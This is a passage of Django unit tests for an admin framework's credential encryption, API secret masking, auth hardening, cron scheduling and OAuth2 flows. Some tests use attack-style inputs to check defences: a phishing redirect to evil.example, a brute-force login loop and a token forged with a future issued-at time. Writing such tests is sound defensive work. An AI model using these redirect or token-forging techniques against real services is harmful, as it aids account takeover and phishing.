        with mock.patch.dict(os.environ, {ENV_KEY: new_key, ENV_OLD_KEYS: old_key}, clear=True):
            self.assertEqual(decrypt(old_cipher), 'secret')
            # 存量明文记录（三个模型）
            srv = Server.objects.create(name='h', host='1.2.3.4', username='root')
            cred = Credential.objects.create(name='c', code='c1')
            platform = MonitorPlatform.objects.create(name='m', code='m1',
                                                      url='http://localhost')
            # 绕过 save() 的自动加密，模拟历史存量明文
            Server.objects.filter(pk=srv.pk).update(password='plain-pass')
            Credential.objects.filter(pk=cred.pk).update(password='cred-pass')
            MonitorPlatform.objects.filter(pk=platform.pk).update(auth_token='tok')
            out = io.StringIO()
            call_command('encrypt_ops_credentials', stdout=out)
            self.assertIn('3 条记录', out.getvalue())
            srv.refresh_from_db(); cred.refresh_from_db(); platform.refresh_from_db()
            self.assertEqual(srv.get_password(), 'plain-pass')
            self.assertEqual(cred.get_password(), 'cred-pass')
            self.assertEqual(platform.get_auth_token(), 'tok')

    def test_ai_save_error_returns_500(self):
        """AI 配置保存失败不能伪装成功。"""
        import json
        from unittest import mock
        from django.test import RequestFactory
        from django_layuix.ai.views import ai_config_save
        from .models import AuthToken

        req = RequestFactory().post('/save/',
            data=json.dumps({'name': 'x', 'provider': 'custom',
                             'api_key': 'sk-test', 'model': 'm'}),
            content_type='application/json')
        req.user = self.admin
        with mock.patch('django_layuix.ai.views._save_ai_configs',
                        side_effect=RuntimeError('db down')):
            resp = ai_config_save(req)
        self.assertEqual(resp.status_code, 500)

    def test_server_update_preserves_masked_credentials(self):
        """审查修复：编辑服务器提交掩码 '******' 不覆盖真实凭据。"""
        import json
        import os
        from unittest import mock
        from cryptography.fernet import Fernet
        from django.test import RequestFactory
        from django_layuix.ops.views import server_update
        from django_layuix.ops.models import Server

        key = Fernet.generate_key().decode()
        with mock.patch.dict(os.environ, {'LAYUIX_OPS_FERNET_KEY': key}):
            srv = Server.objects.create(
                name='host', host='1.2.3.4', username='root', password='RealSecret',
            )
            original = srv.password
            req = RequestFactory().put('/update/',
                data=json.dumps({'password': '******', 'private_key': '',
                                 'description': 'changed'}),
                content_type='application/json')
            req.user = self.admin
            resp = server_update(req, srv.pk)
            self.assertEqual(resp.status_code, 200)
            srv.refresh_from_db()
            self.assertEqual(srv.password, original)
            self.assertEqual(srv.get_password(), 'RealSecret')

    def test_review_fixes_ai_route_guard_and_secure_cookie(self):
        """审查修复：AI 路由仅装 ai app 时注册；跨站 iframe 自动补 Secure。"""
        import importlib
        from unittest import mock
        from django.conf import settings
        from django.test import override_settings
        from django.urls import resolve, Resolver404
        from .apps import RbacConfig

        # 可选 App 路由注册前必须检查 app registry（避免未迁移时访问不存在表）
        import inspect
        from . import apps as rbac_apps
        src = inspect.getsource(rbac_apps)
        self.assertIn("django_apps.is_installed(app_name)", src)
        self.assertIn("django_apps.is_installed('django_layuix.ops')", src)
        self.assertIn("django_layuix.ai", src)

        # 跨站 iframe 开关：SameSite=None 必须配 Secure
        app = RbacConfig('django_layuix.rbac', importlib.import_module('django_layuix.rbac'))
        with override_settings(LAYUIX_IFRAME_CROSS_ORIGIN=True,
                               CSRF_COOKIE_SAMESITE='Lax', SESSION_COOKIE_SAMESITE='Lax',
                               CSRF_COOKIE_SECURE=False, SESSION_COOKIE_SECURE=False):
            app._ensure_base_app_registered()
            self.assertEqual(settings.CSRF_COOKIE_SAMESITE, 'None')
            self.assertTrue(settings.CSRF_COOKIE_SECURE)
            self.assertTrue(settings.SESSION_COOKIE_SECURE)

    def test_originless_public_write_rejected_by_default(self):
        """iframe 解耦：无 Origin 的公共写默认 403，显式开关才放行。"""
        import json
        from unittest import mock
        from django.test import RequestFactory
        from django_layuix.rbac.middleware import ApiOriginGuardMiddleware

        mw = ApiOriginGuardMiddleware(lambda r: None)
        req = RequestFactory().post('/admin/api/rbac/login/',
            data=json.dumps({'username': 'u', 'password': 'p'}),
            content_type='application/json')
        self.assertTrue(mw._is_public_api_path(req.path))
        with mock.patch('django_layuix.rbac.token_auth.token_authenticate',
                        return_value=None):
            resp = mw(req)
        self.assertEqual(resp.status_code, 403)

        from django.test import override_settings
        with mock.patch('django_layuix.rbac.token_auth.token_authenticate',
                        return_value=None), \
             override_settings(LAYUIX_ALLOW_ORIGINLESS_PUBLIC_WRITES=True):
            resp2 = mw(req)
        self.assertIsNone(resp2)  # 放行：get_response 返回 None

    def test_auth_hardening_next_throttle_iat(self):
        """认证加固：next 开放重定向拦截、登录失败限流、iat 校验。"""
        import json
        import time
        from unittest import mock
        from django.core.cache import cache
        from django.test import RequestFactory
        from django_layuix.rbac.views import api_login
        from django_layuix.rbac.token_auth import (
            generate_token_pair, verify_token, _b64url_decode, _b64url_encode,
        )
        from django.contrib.auth import get_user_model

        cache.clear()
        user = get_user_model().objects.create_superuser(
            username='auth_admin', password='WrongPass123',
        )

        req = RequestFactory().post('/admin/api/rbac/login/',
            data=json.dumps({'username': 'auth_admin', 'password': 'WrongPass123',
                             'next': 'https://evil.example/phish'}),
            content_type='application/json')
        with mock.patch('django.contrib.auth.authenticate', return_value=user), \
             mock.patch('django.contrib.auth.login'), \
             mock.patch('django_layuix.rbac.token_auth.generate_token_pair',
                        return_value={'access_token': 'a', 'refresh_token': 'r',
                                      'token_type': 'Bearer', 'expires_in': 1,
                                      'refresh_expires_in': 1}):
            resp = api_login(req)
        self.assertEqual(resp.status_code, 200)
        self.assertEqual(json.loads(resp.content.decode())['data']['next'], '/admin/')

        cache.clear()
        fail_req = RequestFactory().post('/admin/api/rbac/login/',
            data=json.dumps({'username': 'brute_user', 'password': 'bad'}),
            content_type='application/json')
        with mock.patch('django.contrib.auth.authenticate', return_value=None):
            codes = [api_login(fail_req).status_code for _ in range(6)]
        self.assertEqual(codes[-1], 429)

        pair = generate_token_pair(user)
        token = pair['access_token']
        header_b64, payload_b64, sig_b64 = token.split('.')
        payload = json.loads(_b64url_decode(payload_b64).decode())
        payload['iat'] = int(time.time()) + 600
        bad_token = '%s.%s.%s' % (header_b64, _b64url_encode(
            json.dumps(payload, separators=(',', ':')).encode()), sig_b64)
        result = verify_token(bad_token)
        self.assertFalse(result['valid'])
        self.assertIn('issued-at', result['error'])
        cache.clear()

    def test_theme_only_dashboard_core_api(self):
        """主题-only：核心 system-info API 可用且不依赖 rbac 表。"""
        from django.urls import resolve
        from django.test import RequestFactory
        from django.contrib.auth import get_user_model
        from django_layuix.core_api import system_info_view, core_mode_view

        self.assertEqual(
            resolve('/admin/api/core/system-info/').func.__name__, 'system_info_view'
        )
        self.assertEqual(resolve('/admin/api/core/mode/').func.__name__, 'core_mode_view')

        req = RequestFactory().get('/api/core/system-info/')
        req.user = get_user_model().objects.create_superuser(
            username='dash_admin', password='pass12345',
        )
        resp = system_info_view(req)
        self.assertEqual(resp.status_code, 200)
        import json
        data = json.loads(resp.content.decode())['data']
        self.assertIn('cpu_percent', data)
        self.assertIn('memory', data)
        self.assertIn('disk', data)
        self.assertIn('network', data)

    def test_cron_weekday_uses_standard_cron_semantics(self):
        """动态轮询按标准 cron 0/7=周日、1=周一…6=周六判断是否触发。"""
        from datetime import datetime

        class FakeRow:
            def __init__(self, pk, expression):
                self.pk = pk
                self.cron_expression = expression

        cases = [
            (datetime(2026, 12, 6, 9, 0), '0'),    # 周日
            (datetime(2026, 12, 7, 9, 0), '1'),    # 周一
            (datetime(2026, 12, 12, 9, 0), '6'),   # 周六
            (datetime(2026, 12, 6, 9, 0), '7'),    # 7 也是周日
            (datetime(2026, 12, 6, 9, 0), '0,6'),  # 周日+周六列表
        ]
        for clock, weekday in cases:
            with self.subTest(clock=clock, weekday=weekday):
                runner = self._poll_scheduled_commands_at(
                    clock, [FakeRow(1, '0 9 * * %s' % weekday)]
                )
                runner.assert_called_once_with(1)

    def test_poll_scheduled_commands_matches_only_due_rows(self):
        """动态轮询按当前时间匹配五段 cron，未命中/非法表达式不执行。"""
        from datetime import datetime

        class FakeRow:
            def __init__(self, pk, expression):
                self.pk = pk
                self.cron_expression = expression

        rows = [
            FakeRow(1, '30 9 * * *'),       # 完全匹配
            FakeRow(2, '31 9 * * *'),       # 分钟不匹配
            FakeRow(3, '30 10 * * *'),      # 小时不匹配
            FakeRow(4, '30 9 12 * *'),      # 日不匹配
            FakeRow(5, '30 9 * 1 *'),       # 月不匹配
            FakeRow(6, '30 9 * * 5'),       # 周五匹配
            FakeRow(7, '30 9 * * 0,6'),     # 周不匹配
            FakeRow(8, 'bad * * * *'),      # 非法表达式跳过
        ]
        runner = self._poll_scheduled_commands_at(
            datetime(2026, 12, 11, 9, 30), rows
        )
        self.assertEqual(
            [call.args[0] for call in runner.call_args_list], [1, 6]
        )

    def test_poll_scheduled_commands_continues_after_task_failure(self):
        """单个定时任务失败不得阻断同轮后续任务，异常日志需保留任务 ID。"""
        import asyncio
        from datetime import datetime as real_datetime

        from django_layuix.integrations import arq
        from django_layuix.ops.models import ScheduledCommand

        class FrozenDatetime(real_datetime):
            @classmethod
            def now(cls, tz=None):
                return real_datetime(2026, 12, 11, 9, 30)

        class FakeRow:
            def __init__(self, pk):
                self.pk = pk
                self.cron_expression = '30 9 * * *'

        rows = [FakeRow(101), FakeRow(202)]
        runner = mock.Mock(side_effect=[RuntimeError('boom'), {'ok': True}])
        with mock.patch.object(
            ScheduledCommand.objects, 'filter', return_value=rows
        ), mock.patch.object(
            arq, '_run_scheduled_command_sync', runner
        ), mock.patch.object(
            arq.logger, 'exception'
        ) as exception_logger, mock.patch(
            'datetime.datetime', FrozenDatetime
        ):
            asyncio.run(arq.poll_scheduled_commands(None))

        self.assertEqual(
            [call.args[0] for call in runner.call_args_list], [101, 202]
        )
        exception_logger.assert_called_once()
        self.assertEqual(exception_logger.call_args.args[1], 101)

    def test_cron_parser_supports_step_and_ranges(self):
        """ARQ cron 解析支持 */n、区间、列表；前端默认 */5 必须生效。"""
        from django_layuix.integrations.arq import parse_cron_field

        self.assertEqual(parse_cron_field('*'), None)
        self.assertEqual(parse_cron_field('5'), 5)
        self.assertEqual(parse_cron_field('*/5'), [0, 5, 10, 15, 20, 25, 30, 35, 40, 45, 50, 55])
        self.assertEqual(parse_cron_field('1-3'), [1, 2, 3])
        self.assertEqual(parse_cron_field('1,3,5'), [1, 3, 5])
        with self.assertRaises(ValueError):
            parse_cron_field('invalid')
        with self.assertRaises(ValueError):
            parse_cron_field('99', 0, 23)

    def test_ops_automation_models_and_time_fields(self):
        """P1/P2：凭据/审计/定时任务模型存在，时间字段已统一为 create_time/update_time。"""
        import os
        from unittest import mock
        from cryptography.fernet import Fernet
        from django_layuix.ops.models import (
            Credential, SshOperationLog, ScheduledCommand, MonitorPlatform, Server,
        )
        from django_layuix.ai.models import (
            AIModelConfig, SkillDefinition, MCPServer,
        )

        mutable_models = (Credential, ScheduledCommand, MonitorPlatform,
                          AIModelConfig, SkillDefinition, MCPServer)
        for model in mutable_models + (SshOperationLog,):
            names = {f.name for f in model._meta.fields}
            self.assertIn('create_time', names, model.__name__)
            self.assertNotIn('created_at', names, model.__name__)
            self.assertNotIn('updated_at', names, model.__name__)
        for model in mutable_models:
            self.assertIn('update_time', {f.name for f in model._meta.fields}, model.__name__)

        key = Fernet.generate_key().decode()
        with mock.patch.dict(os.environ, {'LAYUIX_OPS_FERNET_KEY': key}):
            cred = Credential.objects.create(name='root', code='root-pwd',
                                             password='Secret123', cred_type='password')
            self.assertNotEqual(cred.password, 'Secret123')
            self.assertEqual(cred.get_password(), 'Secret123')
        self.assertEqual(SshOperationLog._meta.db_table, 'ops_ssh_operation_log')
        self.assertEqual(ScheduledCommand._meta.db_table, 'ops_scheduled_command')

    def test_review_bugs_fixed(self):
        """审查修复：AI 旧路由移除、删除真删库、新建权限、局部更新不覆盖凭据。"""
        from django.urls import resolve, Resolver404
        from django.contrib.auth import get_user_model
        from django_layuix.ai.models import AIModelConfig
        from django_layuix.ops.models import Server

        # 旧 AI 路由已移除（不再解析到 ops/ai 视图）
        from django_layuix.ops import views as ops_views
        for path in ['/admin/api/ops/ai/config/list/', '/admin/api/ops/ai/analyze-log/']:
            try:
                matched = resolve(path).func
            except Resolver404:
                continue
            self.assertNotIn(matched, [
                getattr(ops_views, name) for name in ('ai_config_list', 'ai_analyze_log')
                if hasattr(ops_views, name)
            ])

        # 局部 update_fields 不覆盖凭据
        import os
        from unittest import mock
        from cryptography.fernet import Fernet
        key = Fernet.generate_key().decode()
        with mock.patch.dict(os.environ, {'LAYUIX_OPS_FERNET_KEY': key}):
            srv = Server.objects.create(name='h', host='1.2.3.4', username='root',
                                        password='secret')
            encrypted = srv.password
            srv.name = 'renamed'
            srv.save(update_fields=['name'])
            srv.refresh_from_db()
            self.assertEqual(srv.password, encrypted)

    def test_ops_credentials_encrypted_and_api_masked(self):
        """Server 凭据加密：save 自动加密、读取解密、API 不回显明文。"""
        import os
        from unittest import mock
        from django.core.exceptions import ImproperlyConfigured
        from django.contrib.auth import get_user_model
        from django.test import override_settings
        from django_layuix.ops.crypto import ENV_KEY, encrypt, decrypt, is_encrypted
        from django_layuix.ops.models import Server

        from cryptography.fernet import Fernet
        key = Fernet.generate_key().decode()

        with mock.patch.dict(os.environ, {ENV_KEY: key}):
            server = Server.objects.create(
                name='secure-host', host='10.0.0.1', username='root',
                password='PlainPass123', private_key='-----BEGIN KEY-----',
            )
            self.assertTrue(is_encrypted(server.password))
            self.assertNotEqual(server.password, 'PlainPass123')
            self.assertEqual(server.get_password(), 'PlainPass123')
            self.assertEqual(server.get_private_key(), '-----BEGIN KEY-----')

            # 存量明文兼容：绕过 save 直接写入明文
            Server.objects.filter(pk=server.pk).update(password='LegacyPlain')
            server.refresh_from_db()
            self.assertEqual(server.get_password(), 'LegacyPlain')

            # API 脱敏
            force_login_with_token(self.client, get_user_model().objects.create_superuser(
                username='crypto_admin', password='pass12345',
            ))
            # 通过 HTTP 层验证：凭据明文绝不出现在响应中
            resp = self.client.get('/admin/api/ops/servers/%d/detail/' % server.pk)
            self.assertEqual(resp.status_code, 200)
            body = resp.content.decode()
            self.assertNotIn('LegacyPlain', body)
            self.assertNotIn('PlainPass123', body)
            self.assertNotIn('-----BEGIN KEY-----', body)
            self.assertNotIn('gAAAAA', body)  # 密文也不外泄

        # 密钥缺失：明确报错，不静默降级
        with mock.patch.dict(os.environ, {}, clear=True), override_settings(
            LAYUIX_OPS_FERNET_KEY=''
        ):
            with self.assertRaises(ImproperlyConfigured):
                encrypt('some-value')

    def test_terminal_page_permission_guard_uses_token_aware_userinfo(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix' / 'static' / 'layui' / 'js'
                  / 'common.js').read_text(encoding='utf-8-sig')
        self.assertIn(
            "'/static/layui/pages/server-terminal.html': 'server:terminal_shell'",
            common,
        )
        self.assertIn("if (token) options.headers.Authorization = 'Bearer ' + token;", common)
        self.assertIn("fetch('/admin/api/rbac/userinfo/', userinfoFetchOptions())", common)
        self.assertNotIn(
            "fetch('/admin/api/rbac/userinfo/', {credentials: 'same-origin'})",
            common,
        )

    def test_scheduled_task_uses_tag_multi_select(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'server.html').read_text(encoding='utf-8-sig')
        self.assertIn('id="schedServerSelect"', source)
        self.assertIn('LayuiUI.tagMultiSelect(', source)
        self.assertNotIn('class="ops-multi-select__tag"', source)
        self.assertNotIn('data-server-id=', source)
        self.assertIn('d.server_ids=serverSelect?serverSelect.getSelectedIds():[]', source)
        self.assertNotIn('id="schedServers" multiple lay-ignore', source)
        self.assertNotIn('id="schedServerPicker"', source)
        self.assertNotIn('id="schedServerSearch"', source)
        self.assertNotIn('id="schedServerList"', source)
        self.assertNotIn('data-remove-sched-server', source)

    def test_audit_detail_dialog_is_wide_and_wraps_long_text(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'server.html').read_text(encoding='utf-8-sig')
        self.assertIn('.ops-audit-detail__output', source)
        self.assertIn('overflow-wrap: anywhere;', source)
        self.assertIn('Math.min(980, Math.max(760, window.innerWidth - 120))', source)
        self.assertIn("area: [detailWidth + 'px', 'auto']", source)
        self.assertIn("btn: [t('common.cancel')]", source)
        self.assertIn("maxHeight: '80vh'", source)
        self.assertIn('LayuiUI.dialog({', source)
        self.assertNotIn('detailHeight', source)
        self.assertNotIn("area:'640px'", source)

    def test_server_log_error_uses_generic_message(self):
        from unittest import mock

        from django.contrib.auth import get_user_model
        from django_layuix.ops.models import Server

        from cryptography.fernet import Fernet

        admin = get_user_model().objects.create_superuser(
            'log-error-admin', 'log-error@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
        with override_settings(LAYUIX_OPS_FERNET_KEY=Fernet.generate_key().decode()):
            server = Server.objects.create(
                name='日志异常服务器', host='127.0.0.1', port=22, username='root',
                auth_type='password', password='secret',
            )
            with mock.patch.object(
                Server, 'get_ssh_client', side_effect=TimeoutError('timed out')
            ):
                response = self.client.post(
                    '/admin/api/ops/servers/%d/log/' % server.pk,
                    {'log_path': '/var/log/syslog', 'lines': 200},
                    content_type='application/json',
                )
        self.assertEqual(response.status_code, 500)
        self.assertEqual(response.json()['msg'], '请联系管理员！')
        self.assertNotIn('timed out', response.content.decode())

    def test_ai_app_split_compatibility(self):
        """AI 拆 App 后：re-export 可用、Skill/MCP 模型存在，提示词模型已移除。"""
        from django_layuix.ops.models import AIModelConfig as LegacyAI
        from django_layuix.ai import models as ai_models
        from django_layuix.ai.models import AIModelConfig, SkillDefinition, MCPServer

        self.assertIs(LegacyAI, AIModelConfig)
        self.assertEqual(AIModelConfig._meta.db_table, 'ops_ai_model_config')
        self.assertFalse(hasattr(ai_models, 'PromptTemplate'))
        self.assertEqual(SkillDefinition._meta.db_table, 'ai_skill_definition')
        self.assertEqual(MCPServer._meta.db_table, 'ai_mcp_server')

        from django_layuix.ops.models import MonitorPlatform
        self.assertEqual(MonitorPlatform._meta.db_table, 'ops_monitor_platform')

    def test_db_constraints_enforced(self):
        """4 项 DB 约束生效：默认模板/租户唯一、软删释放 catalog_key、status 范围。"""
        from django.contrib.auth import get_user_model
        from django.db import IntegrityError, transaction
        from .models import Menu, MessageTemplate, Tenant, TenantMembership

        # 默认模板：save() 会主动清掉旧默认，因此用 bulk_create 直接验证 DB 唯一键
        MessageTemplate.objects.bulk_create([
            MessageTemplate(
                code='default-a', name='A', subject='s', content='c',
                template_type='markdown', is_default=True, default_key='tpl:markdown:0',
            ),
        ])
        with self.assertRaises(IntegrityError):
            with transaction.atomic():
                MessageTemplate.objects.bulk_create([
                    MessageTemplate(
                        code='default-b', name='B', subject='s', content='c',
                        template_type='markdown', is_default=True, default_key='tpl:markdown:0',
                    ),
                ])

        # 默认租户：同样绕过 save() 归一化，直接验证 default_key 唯一约束
        user = get_user_model().objects.create(username='constraint_user')
        tenant1 = Tenant.objects.create(name='T1', code='t1')
        tenant2 = Tenant.objects.create(name='T2', code='t2')
        with self.assertRaises(IntegrityError):
            with transaction.atomic():
                TenantMembership.objects.bulk_create([
                    TenantMembership(
                        tenant=tenant1, user=user, is_default=True,
                        default_key='tenant:%s' % user.pk,
                    ),
                    TenantMembership(
                        tenant=tenant2, user=user, is_default=True,
                        default_key='tenant:%s' % user.pk,
                    ),
                ])

        # 软删菜单释放 catalog_key
        menu = Menu.objects.create(name='Catalog', permission='test:catalog',
                                   menu_type=1, plugin_key='permission_catalog')
        self.assertEqual(menu.catalog_key, 'permission_catalog:test:catalog')
        menu.soft_delete()
        self.assertIsNone(menu.catalog_key)
        Menu.objects.create(name='Catalog2', permission='test:catalog',
                            menu_type=1, plugin_key='permission_catalog')

    def test_initial_migration_has_no_replaces(self):
        """0001 作为初始迁移不能残留 replaces，否则已有库会被 loader 剔除。"""
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/rbac/migrations/0001_initial.py').read_text(
            encoding='utf-8-sig'
        )
        self.assertNotIn('replaces', source, 'squash 产物作为初始迁移发布必须删除 replaces')

    def test_recent_fields_use_incremental_migration(self):
        root = Path(__file__).resolve().parents[2]
        base = (root / 'django_layuix/rbac/migrations/0001_initial.py').read_text(
            encoding='utf-8-sig'
        )
        incremental = (root / 'django_layuix/rbac/migrations/0002_sync_recent_features.py').read_text(
            encoding='utf-8-sig'
        )
        self.assertNotIn("('custom_theme',", base)
        self.assertNotIn("name='OAuth2SigningKey'", base)
        self.assertNotIn("name='OAuth2DeviceCode'", base)
        self.assertIn("('django_layuix_rbac', '0001_initial')", incremental)
        self.assertIn("name='custom_theme'", incremental)
        self.assertIn("name='nonce'", incremental)
        self.assertIn("name='OAuth2SigningKey'", incremental)
        self.assertIn("name='OAuth2DeviceCode'", incremental)

    def test_docs_index_tracks_archived_roadmap_status(self):
        root = Path(__file__).resolve().parents[2]
        index = (root / 'docs/DOCS_INDEX.md').read_text(encoding='utf-8-sig')
        self.assertIn('## 3. 历史归档', index)
        self.assertIn('## 4. 历史路线图落地状态（已归档）', index)
        self.assertIn('历史评审、旧版升级说明、过期路线图与快速上手文档已删除', index)
        self.assertIn('普通 `init_menu`', index)
        self.assertNotIn('【待确认】是否为任职历史增加批量导出', index)
        self.assertNotIn('【待确认】是否扩展到网格/小区级数据', index)

    def test_menu_table_keeps_hierarchy_visible(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/menu.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("layui.use(['table', 'tree', 'treeTable', 'form', 'layer']", source)
        self.assertIn("parent_id: parentId || 0", source)
        self.assertIn('ancestors: path.slice(0, -1)', source)
        self.assertIn('isParent: !!(item.children && item.children.length)', source)
        self.assertIn("treeTable.render(options)", source)
        self.assertIn(
            "customName: {id: 'id', pid: 'parent_id', children: 'children'}", source
        )
        self.assertIn("data: {isSimpleData: true, rootPid: 0, cascade: 'all'}", source)
        self.assertIn('view: {expandAllDefault: true, showIcon: false}', source)
        self.assertIn("field: 'name', title: t('menu.name'), minWidth: 240, fixed: 'left'", source)
        self.assertNotIn('flattenTree', source)
        self.assertNotIn('parent_name', source)

    def test_sidebar_hides_permission_catalog_internal_nodes(self):
        root = Path(__file__).resolve().parents[2]
        index = (root / 'django_layuix/templates/admin/index.html').read_text(
            encoding='utf-8'
        )
        self.assertIn('return c.menu_type === 1 || c.menu_type === 2;', index)
        engine = (root / 'django_layuix/rbac/engine.py').read_text(encoding='utf-8-sig')
        self.assertIn("{'permission_catalog'}", engine)

        from django_layuix.rbac.engine import visible_menu_queryset

        queryset = visible_menu_queryset(self.admin, 'backend')
        names = list(queryset.values_list('name', flat=True))
        self.assertNotIn('权限目录', names)
        self.assertNotIn('按钮权限目录', names)
        self.assertFalse(queryset.filter(plugin_key='permission_catalog').exists())

    def test_permission_page_title_matches_sidebar_menu(self):
        root = Path(__file__).resolve().parents[2]
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("'permission.title': '权限总览'", i18n)
        self.assertIn("'permission.title': 'Permission Overview'", i18n)
        page = (root / 'django_layuix/static/layui/pages/permission.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('<title data-i18n="permission.title">权限总览</title>', page)
        self.assertIn('<div class="data-title" data-i18n="permission.title">权限总览</div>', page)


class ImportAuthUsersTransactionTests(TransactionTestCase):
    """导入用户测试需要创建临时源表；MySQL DDL 会隐式提交，必须用 TransactionTestCase。"""

    @staticmethod
    def _drop_legacy_table():
        from django.db import connection

        with connection.cursor() as cursor:
            cursor.execute('DROP TABLE IF EXISTS legacy_user')

    def test_import_auth_users_preserves_password_hash_and_maps_role(self):
        """import_auth_users 原样迁移密码哈希，并按 role-map 绑定角色。"""
        from django.contrib.auth import get_user_model
        from django.core.management import call_command
        from django.db import connection
        from io import StringIO
        from .models import Role

        self.addCleanup(self._drop_legacy_table)
        User = get_user_model()
        role = Role.objects.create(name='Editor', code='editor')
        with connection.cursor() as cursor:
            cursor.execute('''
                CREATE TABLE legacy_user (
                    username varchar(150) NOT NULL PRIMARY KEY,
                    password varchar(128) NOT NULL,
                    email varchar(254) NOT NULL,
                    is_staff integer NOT NULL DEFAULT 0
                )
            ''')
            cursor.execute(
                'INSERT INTO legacy_user (username, password, email, is_staff) VALUES (%s, %s, %s, %s)',
                ['legacy_user', 'pbkdf2_sha256$dummy$hash', 'legacy@example.com', 1],
            )

        out = StringIO()
        call_command(
            'import_auth_users', '--source-table', 'legacy_user',
            '--role-map', 'is_staff=editor', stdout=out,
        )
        user = User.objects.filter(username='legacy_user').first()
        self.assertIsNotNone(user)
        self.assertEqual(user.password, 'pbkdf2_sha256$dummy$hash')
        self.assertEqual(user.email, 'legacy@example.com')
        self.assertTrue(user.roles.filter(pk=role.pk).exists())
        self.assertIn('新建 1', out.getvalue())

    def test_import_auth_users_matches_existing_username_case_insensitively(self):
        """PG 大小写敏感，但用户名重复判定必须与 MySQL 保持一致。"""
        from django.contrib.auth import get_user_model
        from django.core.management import call_command
        from django.db import connection
        from io import StringIO

        self.addCleanup(self._drop_legacy_table)
        User = get_user_model()
        existing = User.objects.create_user(username='admin', password='pass12345')
        with connection.cursor() as cursor:
            cursor.execute('''
                CREATE TABLE legacy_user (
                    username varchar(150) NOT NULL PRIMARY KEY,
                    password varchar(128) NOT NULL,
                    email varchar(254) NOT NULL,
                    is_staff integer NOT NULL DEFAULT 0
                )
            ''')
            cursor.execute(
                'INSERT INTO legacy_user (username, password, email, is_staff) VALUES (%s, %s, %s, %s)',
                ['ADMIN', 'pbkdf2_sha256$dummy$hash', 'mixed@example.com', 0],
            )

        out = StringIO()
        call_command('import_auth_users', '--source-table', 'legacy_user', stdout=out)
        self.assertEqual(User.objects.filter(username__iexact='admin').count(), 1)
        existing.refresh_from_db()
        self.assertEqual(existing.email, 'mixed@example.com')
        self.assertIn('更新 1', out.getvalue())


class OAuth2CompleteServerTests(TestCase):
    """完整 OAuth2 服务端：授权码/PKCE、隐式、密码、刷新、自省、设备码与撤销。"""
    REDIRECT_URI = 'https://client.example/callback'
    AUTHORIZE_URL = '/admin/api/rbac/oauth2/authorize/'
    TOKEN_URL = '/admin/api/rbac/oauth2/token/'
    USERINFO_URL = '/admin/api/rbac/oauth2/userinfo/'
    INTROSPECT_URL = '/admin/api/rbac/oauth2/introspect/'
    REVOKE_URL = '/admin/api/rbac/oauth2/revoke/'
    DEVICE_AUTHORIZE_URL = '/admin/api/rbac/oauth2/device_authorize/'
    DEVICE_CONFIRM_URL = '/admin/api/rbac/oauth2/device/confirm/'
    DEVICE_GRANT = 'urn:ietf:params:oauth:grant-type:device_code'

    def setUp(self):
        User = get_user_model()
        self.user = User.objects.create_user(
            username='oauth-user', password='pass12345',
        )
        self.oauth_client = self._create_client(
            'demo-spa',
            ['authorization_code', 'client_credentials', 'password', 'refresh_token'],
            ['read', 'write'],
        )

    def _create_client(self, client_id, grants, scopes, secret='client-secret'):
        return OAuth2Client.objects.create(
            client_id=client_id,
            client_secret_hash=hash_client_secret(secret),
            name=client_id,
            redirect_uris=[self.REDIRECT_URI],
            grant_types=list(grants),
            scopes=list(scopes),
        )

    def _post_token(self, **params):
        return self.client.post(
            self.TOKEN_URL, params, content_type='application/json'
        )

    def _basic_header(self, client_id, secret):
        raw = ('%s:%s' % (client_id, secret)).encode()
        return 'Basic ' + base64.b64encode(raw).decode()

    def _pkce_s256(self, verifier):
        digest = hashlib.sha256(verifier.encode()).digest()
        return base64.urlsafe_b64encode(digest).decode().rstrip('=')

    def test_authorization_code_pkce_s256_full_flow(self):
        """授权码 + PKCE S256：302 回调、换 token、userinfo、自省与一次性。"""
        self.client.force_login(self.user)
        verifier = 's256-verifier-' + 'x' * 32
        response = self.client.get(self.AUTHORIZE_URL, {
            'response_type': 'code',
            'client_id': self.oauth_client.client_id,
            'redirect_uri': self.REDIRECT_URI,
            'scope': 'read',
            'state': 's256-state',
            'code_challenge': self._pkce_s256(verifier),
            'code_challenge_method': 'S256',
        })
        self.assertEqual(response.status_code, 302)
        parsed = urlparse(response['Location'])
        self.assertEqual('%s://%s%s' % (parsed.scheme, parsed.netloc, parsed.path), self.REDIRECT_URI)
        query = parse_qs(parsed.query)
        self.assertEqual(query['state'], ['s256-state'])
        self.assertTrue(query['code'][0])

        token = self._post_token(
            grant_type='authorization_code', code=query['code'][0],
            redirect_uri=self.REDIRECT_URI, client_id=self.oauth_client.client_id,
            client_secret='client-secret', code_verifier=verifier,
        )
        self.assertEqual(token.status_code, 200)
        payload = token.json()
        self.assertNotIn('data', payload)
        self.assertTrue(payload['access_token'])
        self.assertTrue(payload['refresh_token'])
        self.assertEqual(payload['token_type'], 'Bearer')
        self.assertEqual(payload['scope'], 'read')
        self.assertEqual(token['Cache-Control'], 'no-store')
        self.assertEqual(token['Pragma'], 'no-cache')

        userinfo = self.client.get(
            self.USERINFO_URL, HTTP_AUTHORIZATION='Bearer ' + payload['access_token']
        )
        self.assertEqual(userinfo.status_code, 200)
        self.assertEqual(userinfo.json()['sub'], str(self.user.pk))
        self.assertEqual(userinfo.json()['client_id'], self.oauth_client.client_id)

        introspect = self.client.post(self.INTROSPECT_URL, {
            'token': payload['access_token'], 'token_type_hint': 'access_token',
            'client_id': self.oauth_client.client_id, 'client_secret': 'client-secret',
        }, content_type='application/json')
        self.assertEqual(introspect.status_code, 200)
        self.assertTrue(introspect.json()['active'])
        self.assertEqual(introspect.json()['scope'], 'read')

        replay = self._post_token(
            grant_type='authorization_code', code=query['code'][0],
            redirect_uri=self.REDIRECT_URI, client_id=self.oauth_client.client_id,
            client_secret='client-secret', code_verifier=verifier,
        )
        self.assertEqual(replay.status_code, 400)
        self.assertEqual(replay.json()['error'], 'invalid_grant')

